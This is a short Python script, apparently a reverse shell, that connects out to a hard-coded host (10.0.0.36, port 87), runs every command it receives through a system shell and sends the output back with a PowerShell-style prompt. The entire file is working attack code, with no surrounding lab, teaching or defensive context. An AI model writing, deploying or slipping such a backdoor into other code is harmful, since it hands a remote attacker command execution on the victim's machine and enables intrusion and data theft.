import socket
import subprocess

# Specify the target IP and port
HOST = '10.0.0.36'
PORT = 87

# Create a TCP client socket
with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
    try:
        # Connect to the target
        client.connect((HOST, PORT))
        while True:
            # Receive data from the server
            data = client.recv(65535)
            if not data:
                break

            # Decode the received command
            command = data.decode('utf-8')

            try:
                # Execute the command and capture the output
                result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
                output = result.decode('utf-8')
            except subprocess.CalledProcessError as e:
                output = e.output.decode('utf-8')

            # Append a prompt string to the output
            output += 'PS > '

            # Send the output back to the server
            client.send(output.encode('utf-8'))
    except Exception as e:
        print(f"An error occurred: {e}")
